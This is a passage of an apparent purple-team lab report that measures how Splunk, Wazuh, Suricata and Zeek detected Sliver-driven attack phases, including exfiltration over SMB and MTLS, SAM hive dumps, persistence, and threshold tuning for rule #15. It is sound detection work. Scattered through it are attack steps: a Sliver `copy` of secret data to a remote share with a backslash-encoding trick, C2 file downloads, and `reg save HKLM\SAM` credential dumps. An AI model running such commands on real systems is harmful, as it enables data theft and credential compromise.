**The mechanism is dual, and only half of it was designed.** The two address families are closed by
two different paths:

| Family | What refuses the SYN |
| ------ | -------------------- |
| IPv4 | `Block-THEPUNISHER-SMB` matches on `192.168.182.137`. Windows Firewall evaluates Block before Allow, so it wins. |
| IPv6 | That rule is scoped to an IPv4 address and **cannot** match. No allow rule matches either, because all 17 `File and Printer Sharing` inbound rules are disabled, so the SYN falls through to `DefaultInboundAction: Block`. |

Measured on SPIDERMAN, 15 December: of every rule touching port 445, exactly two are enabled -
`Block-THEPUNISHER-SMB` (Block) and `Allow-DC-SMB` (Allow). The rest are Allow and disabled: `File
and Printer Sharing (SMB-In)` x3, `Netlogon Service (NP-In)`, `Remote Service Management (NP-In)`
x2, `Remote Event Log Management (NP-In)` x2. Every enabled inbound Allow with `LocalPort Any` is
application-scoped (Store apps, Remote Assistance, Wi-Fi Direct) and reaches no SMB service.
`DefaultInboundAction` is `Block` on all three profiles.

Same outcome, two paths, and [the fix recorded in bundle 3b](#the-fix-and-what-it-preserves) is what
closed the second one. **That section's reasoning is now measured and correct**: disabling `File and
Printer Sharing` is scoped to the *service* rather than to an address, so it covers both families by
construction. Only the rule names around it were wrong.

**The block predates this phase by nearly four weeks.** The first record in SPIDERMAN's
`pfirewall.log`, written 10 November at 15:50:45, is `DROP TCP 192.168.182.137 192.168.182.138 59963
445 52 S ... RECEIVE` - the same geometry as phase 11. Inbound 445 from THEPUNISHER was therefore
already refused on 10 November. **Which of the two paths carried IPv4 on 4 December is not
determinable**: the rule state was measured on 15 December, and no policy modification time can date
it, because the rules are local.

**Execution.** Sliver `execute -o` with 4-backslash encoding to bypass Sliver backslash stripping (2 backslashes become 1 after Sliver strips them):

```
copy C:\Users\frankcastle\Desktop\secret_data.txt \\\\SPIDERMAN\BenignShare\
```

Result: `0 file(s) copied. The network path was not found.`

**Firewall block confirmed.** No SMB connection established. The rule worked as designed.

### Two instruments, measured 15 December, agreeing packet for packet

The Zeek prediction in this section was written as *"would appear"*. It was run on 15 December
against the 4 December data and it holds, with the full conn.log columns rather than the first
twelve:

| `_time` | `orig_p` | `duration` | `history` | `orig_pkts` | `resp_pkts` | `conn_state` |
| ------- | -------- | ---------- | --------- | ----------- | ----------- | ------------ |
| 18:25:41.859 | 56445 | 3.162310 | `S` | **3** | 0 | `S0` |
| 18:25:42.984 | 56476 | 3.239176 | `S` | **3** | 0 | `S0` |
| 18:25:49.027 | 56445 | `-` | `S` | **1** | 0 | `S0` |
| 18:25:50.323 | 56476 | `-` | `S` | **1** | 0 | `S0` |
| 18:25:57.120 | 56445 | `-` | `S` | **1** | 0 | `S0` |
| 18:25:58.425 | 56476 | `-` | `S` | **1** | 0 | `S0` |

`resp_pkts = 0` on all six is the strong form of `S0`: not merely no SYN-ACK, but **no packet of any
kind came back**. That rules out SPIDERMAN answering and THEPUNISHER discarding the answer.
Independently, `LocalPort 445` on the blocking rule could not have matched a SYN-ACK anyway, since
one would arrive on the ephemeral port 56445.

SPIDERMAN's own firewall log covers the same event from the host side. Ten `DROP TCP ... RECEIVE`
records to port 445, five per family, re-queried on 15 December over a window four times wider
(18:20 to 18:30) with no additional records found, so the count of ten is complete rather than
truncated:

| Family | `sport` | Seconds | Gaps |
| ------ | ------- | ------- | ---- |
| IPv4 | 56445 | 18:25:42, 43, 45, 49, 57 | 1, 2, 4, 8 |
| IPv6 | 56476 | 18:25:43, 44, 46, 50, 58 | 1, 2, 4, 8 |

**Zeek's `3 + 1 + 1` packets per family is exactly the five firewall records per family.** Neither
instrument missed anything. This is the only event in v4 corroborated at packet granularity by a
host-side control log and an independent network sensor at once.

### Neither count is a count of attempts

The gaps are `1, 2, 4, 8`, the source port is constant, and on the 15 December control the TCP
sequence number was constant too. That is **one connection attempt per address family**, retransmitting
a SYN five times, not five attempts. The same signature was reproduced deliberately on 15 December
from THEPUNISHER to SPIDERMAN on 445: `sport 49767`, sequence `378537247` on all five, at `15:59:45`,
`:46`, `:48`, `:52` and `16:00:00`.

So the two instruments carve one event three different ways:

| Reading | Count per family | What it actually counts |
| ------- | ---------------- | ----------------------- |
| Firewall log | 5 | packets |
| Zeek conn.log | 3 | flows, after its attempt timeout splits the sequence |
| Reality | **1** | connection attempts |

Zeek split the sequence because the gap before the fourth SYN exceeded its attempt timeout; the gap
was about four seconds, which is consistent with the default `tcp_attempt_delay` of five, though
that setting was not read. **Any figure in this matrix derived from counting firewall records or
conn.log rows as "attempts" is inflated by a factor of five or three respectively**, and a reader
who takes "ten records" for "ten attempts" is wrong by an order of magnitude.

**Alerting.** No Splunk rule reads connection-state anomalies on internal SMB traffic, so the blocked
attempt is logged twice over and alerted on neither. `conn_state` appears in the repository only at
`detections/sigma/v3_ndr.yml:95`, a Sigma rule never converted to a saved search. (Since 28 December 2026 it has a Splunk
version, [which does not filter on the state](#the-other-rules-over-60-days).)

**Phase 11 verdict.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| Local host firewall rule (`Block-THEPUNISHER-SMB`, inbound on SPIDERMAN) | Blocks successfully; `copy` returns "The network path was not found"; 0 files transferred; one attempt per address family, five SYNs each, `resp_pkts 0` on every Zeek flow; Sliver backslash stripping exposed as artifact (must use 4 backslashes in `execute` to get 2 on target) | M |
| `#15` Large Outbound Transfer | Silent - correct; SMB blocked before data leaves THEPUNISHER | M |

## Phase 12 - C2 Exfil via Sliver MTLS Download - measured 4 Dec 2026

**Technique.** Sliver `download` command over persistent MTLS channel (port 443) to Kali C2 (192.168.182.133). Two files:

- `ntoskrnl.exe` from SPIDERMAN `C:\Windows\System32` via SYSTEM session `3c67a8c9` - 10,859,424 bytes (10.3 MB)
- `secret_data.txt` from THEPUNISHER `C:\Users\frankcastle\Desktop` via frankcastle session `43eabd96` - 5,242,880 bytes (5 MB)

**Zeek telemetry.** `sourcetype=zeek source="*/conn.log"`. 192.168.182.137 (THEPUNISHER) sends 60-83 MB per 10-minute bucket to 192.168.182.133:443 throughout the session. Fields `orig_bytes`, `resp_bytes`, `duration` are not extracted by the Zeek forwarder configuration; rule `#15` compensates with a positional `rex` on `_raw`.

Attribution query (per-destination, 4-hour window, benign ports excluded):

| resp_h | resp_p | Total | MB |
| ------ | ------ | ----- | -- |
| 192.168.182.133 | 443 | 1,780,681,765 bytes | **1,698 MB** |
| 192.168.182.131 | 9997 | 37,987,610 bytes | 36 MB |

One internal destination receives 1,698 MB - unambiguous C2 signal in attribution.

**Rule `#15` - fires, but on every bucket.**

| `_time` | orig_h | MB out | dest_ips | Ports |
| ------- | ------ | ------ | -------- | ----- |
| 17:30 | 192.168.182.137 | 77.83 | 192.168.182.133, 98.66.133.184 | 443 |
| 17:40 | 192.168.182.137 | 72.07 | 192.168.182.133, 20.184.175.9 | 443 |

Rule fires on 25 of 25 buckets for THEPUNISHER. Firing is driven by the persistent Sliver MTLS beacon (60-83 MB/10 min of cumulative C2 traffic), not by the specific file downloads. The 5 MB `secret_data.txt` is below the 10 MB/10 min threshold and is undetectable at the current threshold level. The 10.3 MB `ntoskrnl.exe` from SPIDERMAN does not appear as a standalone bucket - the persistent MTLS connection accumulates bytes across the entire session and Zeek writes the final conn.log entry only at connection teardown.

**Comparison with v3 (CASE-06).** In v3, exfil was 15 MB and 55 MB via HTTP PUT on port 8080 - visible as distinct large flows within a 10-minute window. In v4, Sliver MTLS downloads ride a persistent port 443 connection alongside continuous C2 traffic. The rule fires on both but for different reasons: v3 fires on the transfer; v4 fires on the channel. (Corrected 28 December 2026: the two transfers are from the before run of 6 November, on ports 8080 and 8081, and not from v3. The comparison is between the before run and step 7.)

**Phase 12 verdict.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| `#15` Large Outbound Transfer | Fires continuously; 25 of 25 buckets for THEPUNISHER exceed 10 MB threshold; firing driven by persistent Sliver MTLS beacon, not by specific file download; attribution query isolates 192.168.182.133:443 at 1,698 MB total - the C2 IP is the dominant destination by ~~three orders of magnitude~~ a factor of 47 (corrected 28 December 2026); individual file downloads not distinguishable from channel noise in conn.log | M |

## Wazuh, Suricata, Zeek - step-7 phases (8-12) - measured 4 Dec 2026

**Query run:**

```spl
index=main sourcetype=wazuh earliest=-6h
| stats count by rule.id rule.description agent.name
| sort -count
| head 30
```

**Top attack-correlated Wazuh rules (non-noise):**

| rule.id | description | agent | count | Phase |
| ------- | ----------- | ----- | ----- | ----- |
| 92052 | Windows command prompt started by an abnormal process | SPIDERMAN | 144 | 8 |
| 92031 | Discovery activity executed | SPIDERMAN | 86 | 8 / 9b |
| 92032 | Suspicious Windows cmd shell execution | SPIDERMAN | 59 | 8 |
| 92039 | A net.exe account discovery command was initiated | SPIDERMAN | 50 | 8 / 9b |
| 92205 | Powershell process created an executable file in Windows root folder | SPIDERMAN | 24 | 8 |
| 92217 | Executable dropped in Windows root folder | HYDRA-DC | 28 | unattributed |
| 92213 | Executable file dropped in folder commonly used by malware | SPIDERMAN | 17 | 8 |
| 61104 | Service startup type was changed | SPIDERMAN | 11 | 8 |
| 92039 | A net.exe account discovery command was initiated | THEPUNISHER | 10 | 9b |
| 92052 | Windows command prompt started by an abnormal process | THEPUNISHER | 10 | 9b |
| 92031 | Discovery activity executed | THEPUNISHER | 20 | 9b |

**Noise excluded from analysis:** `60602` (20,952 app errors THEPUNISHER - ~~Sliver/SharpKatz crash artifacts~~ most likely [its corrupt resource database](#thepunishers-resource-database-was-corrupt-during-the-whole-project), corrected 28 December 2026), `67027` (process created, 9k+ across all hosts, too broad), `60106`/`60137` (logon/logoff).

**Phase 8 (SPIDERMAN SplunkForwarder escalation + credential dump):**

`92052` fires 144 times on SPIDERMAN - `splunkd.exe` spawning `cmd.exe` is not normal Splunk behaviour; Wazuh catches it as "command prompt started by abnormal process". `92032` (suspicious cmd, 59) and `92205` (PS created exe in root, 24) also fire from the same escalation chain. `92213` (exe in malware folder, 17) fires when `svc_update.exe` is staged in `bin\`. `61104` (service startup type changed, 11) fires when the SplunkForwarder scripted-input stanza triggers service changes. Five Wazuh rules fire from a single privesc chain, all on SPIDERMAN.

The credential dump itself (VSS + reg save SAM) does not produce a dedicated Wazuh rule in this run - `reg.exe` is not in the top 30 as a distinct rule. `92031` (discovery, 86) is too broad to attribute specifically to the dump vs recon commands.

**Phase 9b (THEPUNISHER reg save):**

`92031` THEPUNISHER (20) and `92039` THEPUNISHER (10) cover the net.exe recon commands run before the SAM dump. `reg save HKLM\SAM` and `reg save HKLM\SYSTEM` are visible in Sysmon EventCode=1 but no Wazuh rule in this run fires specifically on `reg save` credential access - the counts are merged into generic discovery rules.

**Phase 10 (Scheduled Task Persistence):**

No Wazuh rule for `Register-ScheduledTask` appears in the top 30. The 4698 security event (task scheduled) is ingested by Wazuh but no built-in or custom rule in this estate fires on it. Splunk `#9` fires; Wazuh is silent.

**Phase 11 (SMB exfil - blocked by a local host firewall rule):**

A local rule on SPIDERMAN blocks inbound TCP 445 at the network layer. No process or registry telemetry reaches Wazuh. Silent across all agents - correct, control erases the signal.

**Phase 12 (C2 exfil via Sliver MTLS download):**

Sliver `download` runs inside the persistent MTLS channel. Files are written to Kali (`/home/kali/serve/`), not to any Windows host. No executable drops, no process creation, no registry change on the Windows side. Wazuh is silent.

**Suricata (all phases 8-12, same run):**

1,195,314 events in 6 h. All `tls` and `flow` event types to 192.168.182.133:443. `alert.signature` column is empty for every row - no signatures fired. Sliver MTLS is fully encrypted on port 443; Suricata records the connection metadata but has no rule that matches the traffic pattern. No `fileinfo` events (unlike ~~v3~~ the before run's HTTP PUT which produced `fileinfo` + `http` event types). Suricata is silent across all five phases.

**Zeek NDR (all phases 8-12):**

Zeek conn.log and ssl.log capture all MTLS traffic. Rule `#15` fires on volume (25/25 buckets for THEPUNISHER). No Zeek-specific alert rule fires for privilege escalation, credential access, or task creation - Zeek sees Layer 4/5; host-layer events are outside its scope. The Phase 11 blocked attempt is recorded as state `S0` in conn.log to 192.168.182.138:445 - [measured on 15 December](#two-instruments-measured-15-december-agreeing-packet-for-packet), six flows, `resp_pkts 0` on every one; no shipped rule reads conn-state anomalies on internal SMB.

**Layer verdict table - phases 8-12:**

| Phase | Splunk | Wazuh | Suricata | Zeek |
| ----- | ------ | ----- | -------- | ---- |
| 8 SPIDERMAN priv-esc + cred dump | `#10` N/E (priv gap); no rule on SplunkForwarder abuse | 5 rules fire (92052/92032/92205/92213/61104) - escalation chain visible | silent | conn.log only, no alert |
| 9b SAM dump THEPUNISHER | `#7` measured; not in top 30 for Wazuh | 92031/92039 fire (recon); no specific reg-save rule | silent | conn.log only, no alert |
| 10 Persistence | `#9` fires | silent (no 4698 rule in top 30) | silent | conn.log only, no alert |
| 11 SMB exfil (blocked) | `#15` silent - correct | silent - control erases signal | silent | S0 conn.log, no alert |
| 12 C2 exfil MTLS | `#15` fires continuously on beacon | silent - no host artefacts | silent | conn.log volume only, no alert |

> **Corrected 26 December 2026, three points.** Every "silent" in the Suricata column is
> [not measurable](#suricata-has-never-had-a-signature-loaded), because no signature was loaded. `92213` is
> [not evidence of an implant](#92213-at-level-15-is-powershell-starting-not-the-implant) until its file names are read, so the escalation chain above rests on
> the other four rules. And a custom rule for `4698` does exist: `100210` looks for a download cradle, which
> step 7's task did not have, and it fired on 6 November and [in step 9](#wazuh-in-step-9-two-rules).
>
> **A fourth, 28 December 2026.** A built-in rule for `4698` exists as well: `60228`, at level 4, for every one of them. One row
> does not reach a list of the thirty most frequent, and whether it was written for step 7's task was not looked up.

**Notable asymmetry.** Wazuh catches the SPIDERMAN escalation that Splunk misses entirely (no shipped rule covers `splunkd` spawning `cmd.exe`). Splunk `#9` catches the persistence that Wazuh misses (~~no built-in Wazuh rule for 4698~~ its built-in rule has level 4, see the note above). Both layers are silent on Phase 12 - the detection gap there is the persistent MTLS channel, not a gap in any single layer.

## The alert history of 4 to 6 December, read 28 December 2026

Step 7's verdicts come from running each search again. What the scheduled rules did on their own in those days had not
been read, as it had been [for the first column](#the-alert-history-which-this-column-should-have-read-first).

```
index=_internal sourcetype=scheduler savedsearch_name="Purple*" fired>0
    earliest="12/04/2026:00:00:00" latest="12/07/2026:00:00:00"
| rex field=sid "_at_(?<slot>\d+)_"
| eval late_min=round((_time-slot)/60,1), ran=strftime(_time,"%m-%d %H:%M"), slot=strftime(slot,"%m-%d %H:%M")
| table ran slot late_min savedsearch_name result_count
| sort ran
```

26 runs raised an alert. Eight of them are pipeline rules. The other 18:

| Rule | Alerted | Step 7 says |
| ---- | ------- | ----------- |
| `#6` Spray Success | 4 Dec 00:50; 6 Dec 14:46 with four rows | ✓ fires, on the spray of 00:41. No attack ran on 6 December, see below |
| `#4` Kerberoasting User-SPN | 4 Dec 02:40 | ✓ fires, on the roast of 02:34:54 |
| `#2` C2 Beacon | 4 Dec 03:30, 15:50, 18:10 | ✓ fires |
| `#14` JA4 | 4 Dec 03:30 with one pair of hosts, 14:50 with two; 5 Dec 19:40 | fires, on reconnects |
| `#7` SAM Hive Dump | 4 Dec 14:50, 17:30, 17:50, 18:00 | ✓ fires |
| `#9` Scheduled Task | 4 Dec 18:20 | ✓ fires, on the task of 18:17:16 |
| `#10` LSASS Access | 4 Dec 16:30; 5 Dec 19:40, 21:30; 6 Dec 14:50 | blocked or silent on both hosts. None of the four is the attack, see below |
| `#3`, `#5`, `#11` | none | ✗ silent |

**The alerts agree with the column.** Each scheduled rule that step 7 marks as firing raised an alert that day, and the
three that it marks silent raised none. `#12`, `#13` and `#15` were not scheduled yet.

**`#10` alerted four times, and never on the attack.** The reads behind it:

```
index=main EventCode=10 TargetImage="*lsass.exe"
    GrantedAccess IN ("0x1438","0x143a","0x1f0fff","0x1f1fff","0x1f2fff","0x1f3fff","0x1fffff")
    earliest="12/04/2026:16:00:00" latest="12/07/2026:00:00:00"
| eval at=strftime(_time,"%m-%d %H:%M:%S")
| stats count values(at) as at by host SourceImage GrantedAccess
```

156 reads, every one at `0x1fffff`, and none on THEPUNISHER. 42 are from `csrss.exe`, `wininit.exe` and
`wazuh-agent.exe`, which the rule already left out. The other 114 account for every row it returned:

| Alert | Rows | What was behind it |
| ----- | ---- | ------------------ |
| 4 Dec 16:30 | 1 | `Sysmon64.exe` on SPIDERMAN at 16:25:55 |
| 5 Dec 19:40 | 1 | the same program on SPIDERMAN, at 21:32:02 the evening before |
| 5 Dec 21:30 | 2 | `Sysmon64.exe` on HYDRA-DC at 21:27:18, and the row above again |
| 6 Dec 14:50 | 112 | 110 from an installer on SPIDERMAN, `D:\setup.exe` and `msiexec.exe`, between 06:20 and 07:04. The other two are `Sysmon64.exe` |

The first three are the false positive that the rule leaves out since 26 December. The fourth is new, and still in: an
installer is not among the ten programs on the list. It is better left there, because attackers use `msiexec.exe` as
well. It was VMware Tools, version 13.0.1.0, being repaired that morning because copy and paste had stopped working after
restarts. The installer's own events name it from 07:04:10 and report it reconfigured, with success, at 07:05:16. They
cover the last of three runs. The two before it, at 06:20 and 06:51, left nothing under that name, and are most likely the
same installer, started and not finished.

**An alert can come a day late.** The read of 21:32:02 fell in the 24 hours in which the rule was quiet about that
program on that host, since it had alerted at 16:30. It was reported at 19:40 the next day, 22 hours after it happened.
`#14` alerted in the same minute, most likely on connections of the same evening.

**No alert came from an old slot.** Each of the 26 runs had its own, at most 14.4 minutes late, so what
[CASE-09](investigations/CASE-09-a-stale-alert-suppressed-a-live-one.md) found on 9 November is not in these days.

**Two things are left open.** `#2` and `#14` alerted at 03:30, ten minutes before the start that
[phase 5](#phase-5---sliver-c2-implant-2--fires--14-fingerprint-holds-threshold-slipped-by-the-session) records, so
something was connecting before it. And the four rows of `#6` on 6 December were not read.

## Step 8 benign window with internet - rule #15 measured, 4 Dec 2026

> **The first version of this section, committed as `7fa32f3`, is withdrawn.** It reported four
> false positives for `#15`, recommended a blanket RFC1918 exclusion and a 50 MB threshold, and
> named a "shipped rule gap" in forwarder traffic. All three were wrong and they had one cause:
> the ad-hoc query behind them did not carry the shipped rule's exclusions, which already cover
> `192.168.182.131:9997`, `192.168.182.150:1514` and `.135` / `.137` as destinations. That is the
> `#15` row of [the table of near-miss searches](#marks) for the second time. The RFC1918
> exclusion would also have blinded the rule to this lab's own exfil, because the C2 and the SMB
> target (`.133`, `.138`) are RFC1918 addresses. It is left on the page rather than deleted, for
> the reason the other withdrawn readings in this file are. Everything below is the shipped search
> text with only the threshold removed.

Step 8 is the second benign window, with working egress on all three guests, and exists to measure
`#15`'s false-positive floor against real internet traffic - the condition the 6 November baseline
could not contain ([CASE-06](investigations/CASE-06-exfil-uncalibrated-threshold.md)).

**Internet fix applied first.** Two overlapping faults: the VMware NAT advertises an IPv6 ULA prefix
with no route out, and UDP/53 from the guests to the DC is lossy. Fixed with
`DisabledComponents = 0x20` by GPO, `Disable-NetAdapterBinding -ComponentID ms_tcpip6` on all three
hosts, and `8.8.8.8` as secondary DNS on SPIDERMAN and THEPUNISHER. Verified with `curl` on each
host. Windows Update stayed blocked by the `NoAutoUpdate=1` policy; a manual `UsoClient` scan did
not visibly start a download, so **Windows Update traffic is not in this window.**

> **Corrected 23 December.** The policy did not stay on. It was removed on all three hosts at about
> 23:55, in the last hour of this window, to let that traffic in, and the scan was repeated. The
> redirect was still in place on both workstations, and on the DC `UsoSvc`, which starts scans and
> downloads, was still disabled. No cumulative update was installed, by
> [the reading of 23 December](#windows-update-frozen-11-nov-2026---declared-with-its-cost). That
> nothing was downloaded was not measured: the search made afterwards counted what the guests sent and
> not what they received.

> **Corrected 22 December.** The two faults are one, and this fix did not end it. With `natIp6Enable = 1`
> the VMware NAT service stops forwarding for a little over a minute in every five, for every guest
> measured, and that is what made UDP/53 look lossy. The replies are late rather than lost, and the
> delay is between the guests and the internet, not between the guests and the DC. The fix above took
> IPv6 off the Windows hosts and left it on in the NAT, so on 5 and 6 December the DC still had 39.7%
> and 30.0% of attempts without a timely reply. Repaired on the host on 22 December. See
> [that day's measurement](#the-dcs-dns-replies-arrive-late-and-the-nats-ipv6-is-the-reason---measured-22-dec-2026).

### Measurement 1 - the shipped rule, threshold removed, top 10 buckets

```spl
source="*conn.log*" NOT _raw="#*" earliest=-10h
| rex field=_raw "^(?P<ts>\S+)\t\S+\t(?P<orig_h>\S+)\t(?P<orig_p>\S+)\t(?P<resp_h>\S+)\t(?P<resp_p>\S+)\t(?P<proto>\S+)\t(?P<service>\S+)\t(?P<duration>\S+)\t(?P<orig_bytes>\S+)\t(?P<resp_bytes>\S+)"
| where orig_h!="-" AND (match(orig_h,"^192\.168\.182\.") OR match(orig_h,"^fd15:4ba5:5a2b:1008:")) AND NOT match(resp_h,"^192\.168\.182\.13[57]$") AND NOT (resp_h="192.168.182.131" AND resp_p="9997") AND NOT (resp_h="192.168.182.150" AND resp_p="1514")
| eval orig_bytes=if(orig_bytes="-",0,tonumber(orig_bytes))
| bucket _time span=10m
| stats sum(orig_bytes) as bytes_out dc(resp_h) as dests values(resp_p) as ports by _time orig_h
| eval mb_out=round(bytes_out/1024/1024,2)
| sort -bytes_out
| head 10
| table _time orig_h mb_out dests ports
```

**All ten rows are THEPUNISHER (`192.168.182.137`), 73.83 to 79.80 MB per bucket, ports 443 and 80.** That
is the Sliver beacon from step 7, still alive. Two consequences: the shipped rule at 10 MB fires on
every one of those buckets with a margin above 7x, and **THEPUNISHER is not benign in this
window**, so its traffic cannot be part of the floor.

### Measurement 2 - the same search with the C2 destination removed

Identical, plus `AND resp_h!="192.168.182.133"` in the `where`, and `head 15`.

| `_time` | `orig_h` | MB | dests |
| ------- | -------- | -- | ----- |
| 4 Dec 16:00 | `192.168.182.138` (SPIDERMAN) | **12.63** | 30 |
| 4 Dec 23:30 | `192.168.182.135` (HYDRA-DC) | 1.76 | 101 |
| 5 Dec 00:00 | `192.168.182.1` | 1.13 | 1 |
| 4 Dec 23:40 | `192.168.182.135` | 1.07 | 73 |
| 4 Dec 23:30 | `192.168.182.137` | 1.00 | 70 |
| 4 Dec 23:30 | `192.168.182.138` | 0.97 | 71 |

The remaining nine rows run down to 0.49 MB. Removing `.133` collapses THEPUNISHER from 74-80 MB to
about 1 MB, which attributes the whole beacon volume to that one destination. The four buckets the
withdrawn reading called false positives (SPIDERMAN 17:10 and 21:30, HYDRA-DC 19:30 and 21:40) are
absent from this output: the shipped exclusions remove them.

### Measurement 3 - attributing the one bucket above 10 MB

```spl
source="*conn.log*" NOT _raw="#*" earliest="12/04/2026:16:00:00" latest="12/04/2026:16:10:00"
| rex field=_raw "^(?P<ts>\S+)\t\S+\t(?P<orig_h>\S+)\t(?P<orig_p>\S+)\t(?P<resp_h>\S+)\t(?P<resp_p>\S+)\t(?P<proto>\S+)\t(?P<service>\S+)\t(?P<duration>\S+)\t(?P<orig_bytes>\S+)\t(?P<resp_bytes>\S+)"
| where orig_h="192.168.182.138" AND NOT match(resp_h,"^192\.168\.182\.13[357]$") AND NOT (resp_h="192.168.182.131" AND resp_p="9997") AND NOT (resp_h="192.168.182.150" AND resp_p="1514")
| eval orig_bytes=if(orig_bytes="-",0,tonumber(orig_bytes))
| stats sum(orig_bytes) as bytes count as conns by resp_h resp_p
| eval MB=round(bytes/1024/1024,2)
| sort -bytes
| head 10
```

| `resp_h` | port | bytes | conns | MB |
| -------- | ---- | ----- | ----- | -- |
| **`20.209.97.107`** | 443 | **13,150,667** | 3 | 12.54 |
| `48.209.109.33` | 443 | 16,567 | 4 | 0.02 |
| `95.101.23.81` | 443 | 14,623 | 8 | 0.01 |

One external address, three connections, 99% of the bucket. **It is the same address the before-run
attributed its false positive to**: `20.209.97.107:443`, 13,091,342 bytes on THEPUNISHER on 6
November (see the `#15` cell above). Two hosts, four weeks apart, near-identical volume to one
Microsoft address: a recurring service upload, not attacker traffic.

**Process not nameable - checked 5 Dec 2026.** `index=main sourcetype=XmlWinEventLog EventCode=3
DestinationIp="20.209.97.107"` returns zero rows for SPIDERMAN, for THEPUNISHER, and with no host
filter at all, over the full 1 Nov to 5 Dec range. This is not a missing query, it is the Sysmon
config: `config/sysmonconfig.xml:270-366` logs `EventCode=3` as an allowlist (`C:\Users`,
`C:\ProgramData`, `C:\Windows\Temp`, `C:\Temp`, and a named list of LOLBins and tools), not a
default-log policy. Nothing running from `C:\Windows\System32` - which is where `svchost.exe`
runs - matches any of those conditions, so any such process is never logged regardless of what it
is. `svchost.exe` hosting Delivery Optimization, Windows Update, or a telemetry uploader is a
plausible guess given the destination and traffic shape, **not a finding** - no evidence here
names the actual process. `OneDrive.exe` would have matched the allowlist (it runs under
`C:\Users\...`), and SPIDERMAN's own `EventCode=3` data for that account was pulled for this check:
it has plenty of Azure/CDN destinations, none of them `20.209.97.107`, which rules OneDrive out
without naming what remains. The destination is attributed;
the process behind it is not nameable from this telemetry, and will not become nameable without a
network-layer capture (Zeek `conn.log`, already how the byte count itself was attributed) or a wider
Sysmon include rule, which is a configuration change, not a query.

> **Named, 28 December 2026, by a query.** It was Defender, uploading a file it had no verdict on. Event `2050` in the
> Defender channel reads 16:02:55 on SPIDERMAN and names `svc_update.exe`, the implant of the escalation chain. So this
> is not a benign source, and "not attacker traffic" above holds only for who sent it. The same event sits beside
> [all four of these uploads](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft). The reading of the threshold below
> stands: volume still cannot tell this upload from a small exfiltration.

### What this measures

| Quantity | Value | Source |
| -------- | ----- | ------ |
| Benign floor, everything except one source | at most 1.76 MB per 10 min | Measurement 2 |
| ~~Benign outlier, recurring~~ [Defender uploading implants](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft) (28 Dec 2026) | 12.5 to 12.63 MB per 10 min, one Azure address, 3 connections | Measurement 3, 6 Nov cell |
| Lowest measured true positive | **14.3 MB** - the 6 Nov IPv4 exfil from `.137`, ports 80, 138, 443, 8080 | `#15` cell above |
| C2 beacon | 73.83 to 79.80 MB per 10 min | Measurement 1 |

**The threshold is not moved, and the data is why.** The recurring benign outlier (12.63 MB) and the
lowest true positive (14.3 MB) are 1.7 MB apart. A threshold that clears the outlier with any
margin - 25 MB, the 50 MB first proposed - **stops the rule firing on the IPv4 exfil**, which is a
detection regression bought to silence one row. A threshold inside the 1.7 MB gap has no margin on
either side. Volume alone cannot separate this benign upload from a small exfil; the destination can
(one Microsoft address over three connections, against an exfil on port 8080), which is the triage rule
CASE-06 states: attribute the destination before judging a row. `#15` stays at 10 MB, and its
measured false-positive profile is **one recurring source, seen once in this window and once on 6
November.**

### Limits of this window

- **About ten hours of one day.** The floor is a lower bound, not a distribution.
- **No Windows Update, no browsing session on THEPUNISHER.** The before-run's other two traffic
  classes were not exercised, so a Windows Update upload burst is untested.
- **THEPUNISHER carries a live implant**, so its egress is measured with `.133` excluded as a
  destination, which is a different search from the shipped one.
- **`192.168.182.1`** (the VMnet8 host adapter, the analyst's browser to Splunk Web on `.131:8000`)
  is counted by the rule. 1.13 MB at most, so it affects no threshold; it is an allowlist
  candidate only if it ever grows.
- **The 10-hour window's historical lookback reaches back into step 7, in Zeek's data even though
  not in wall-clock time - checked 5 Dec 2026.** Step 7 (the after-run, including Phase 9b's SAM
  dump at 15:47 and Phase 10's scheduled task, Splunk hit 18:17:16) ran, and Phase 10's own Defender
  remediation completed (18:48-18:49, see the Phase 10 section above) **before** the internet fix:
  the GPO component, read directly off HYDRA-DC, was created at 22:31:45. **Those two timestamps
  are not on the same scale, and an earlier version of this bullet compared them as if they were.**
  Measured 6 Dec 2026: HYDRA-DC runs `FLE Standard Time` (UTC+2) and THEPUNISHER runs
  `Central Europe Standard Time` (UTC+1), while `(Get-Date).ToUniversalTime()` on the two agrees to
  the seconds between the two commands. The clocks are synchronised; only the displayed zone
  differs. In UTC the comparison is GPO creation at **20:31:45** against Defender remediation at
  **17:48-17:49**, a gap of about two and three quarter hours rather than the four it looked like
  in local time. The ordering is unchanged and that is what the bullet rests on: step 7 ran under
  the same broken-internet condition as the 6 November before-run, and there is no
  network-condition confound between the before and after columns.

  **This is a general hazard, not a detail of this bullet.** Any comparison in this matrix that
  puts a HYDRA-DC local timestamp beside a workstation local timestamp is an hour out, in the
  direction that makes the DC look later. The DC's zone is already on the build list as an item to
  fix; until it is, cross-host reasoning here should be done in UTC.
  What step 8's `earliest=-10h` query does is look *backward* from the evening it ran, which is why
  Phase 9b/10's execution window (15:47 onward) falls inside the same 10-hour span as the benign
  measurement - the two were not happening at the same real time, the later query's lookback simply
  covers the earlier period's Zeek data too. "THEPUNISHER carries a live implant" still means its
  non-`.133` traffic in that earlier part of the window could in principle include attacker activity,
  not just an idle beacon - the `.133` exclusion is a destination filter and holds regardless of
  timing: the hive downloads and the implant upload both travel the Sliver mTLS channel to `.133`,
  which measurement 2 already removes. What is not separately verified is that `OneDriveUpdater.exe`
  (Phase 10's dropped implant, `AtLogOn` trigger) never ran and beaconed to some other address before
  Defender removed it at 18:48 - if it did, and if it called home anywhere other than `.133`, that
  traffic would be sitting uncounted inside the "benign" floor rather than excluded from it. Given the
  task never saw a logon event before removal, this is considered unlikely rather than ruled out.

### What changed in the repository

Nothing in `search =`. The `description` of `#15` said the threshold was a placeholder and told the
reader to expect Windows Update and browser false positives; it now states the measurement above.
The live instance is deployed by hand and keeps the old description text until redeployed, which
changes no behaviour.

| Cell | Before-run | Step 8 | Mark |
| ---- | ---------- | ------ | ---- |
| `#15` Large Outbound Transfer | fires on both exfils, one false positive on a placeholder threshold | threshold measured and kept at 10 MB; one recurring ~~benign~~ source, 12.6 MB, 1.7 MB below the lowest true positive ([Defender uploading implants](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft), 28 Dec 2026); attribution required | M |

## The firewall log wrote the right events at the wrong time - measured 15 Dec 2026

The three Windows guests were suspended on 6 December and resumed on 15 December. On resume, two of
them wrote current events into `pfirewall.log` stamped with a base nine days old, while their
operating-system clocks were correct. The events were real, the ordering was right, and every
